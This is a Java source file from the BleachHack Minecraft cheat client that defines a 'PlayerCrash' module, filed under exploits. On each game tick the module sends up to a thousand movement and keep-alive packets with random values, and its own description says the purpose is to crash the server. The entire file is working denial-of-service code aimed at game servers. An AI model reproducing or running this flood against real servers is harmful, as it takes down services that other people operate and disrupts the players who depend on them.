/*
 * This file is part of the BleachHack distribution (https://github.com/BleachDev/BleachHack/).
 * Copyright (c) 2021 Bleach and contributors.
 *
 * This source code is subject to the terms of the GNU General Public
 * License, version 3. If a copy of the GPL was not distributed with this
 * file, You can obtain one at: https://www.gnu.org/licenses/gpl-3.0.txt
 */
package org.bleachhack.module.mods;

import org.bleachhack.event.events.EventTick;
import org.bleachhack.eventbus.BleachSubscribe;
import org.bleachhack.module.Module;
import org.bleachhack.module.ModuleCategory;
import org.bleachhack.setting.module.SettingSlider;

import net.minecraft.network.protocol.common.ServerboundKeepAlivePacket;
import net.minecraft.network.protocol.game.ServerboundMovePlayerPacket;

public class PlayerCrash extends Module {

	public PlayerCrash() {
		super("PlayerCrash", KEY_UNBOUND, ModuleCategory.EXPLOITS, "Uses cpacketplayer packets to packetify the server so it packets your packet and packs enough to crash.",
				new SettingSlider("Uses", 1, 1000, 100, 0).withDesc("How many packets to send per tick."));
	}

	@BleachSubscribe
	public void onTick(EventTick event) {
		for (int i = 0; i < getSetting(0).asSlider().getValue(); i++) {
			mc.player.connection.send(new ServerboundMovePlayerPacket.StatusOnly(Math.random() >= 0.5, mc.player.horizontalCollision));
			mc.player.connection.send(new ServerboundKeepAlivePacket((int) (Math.random() * 8)));
		}
	}

}
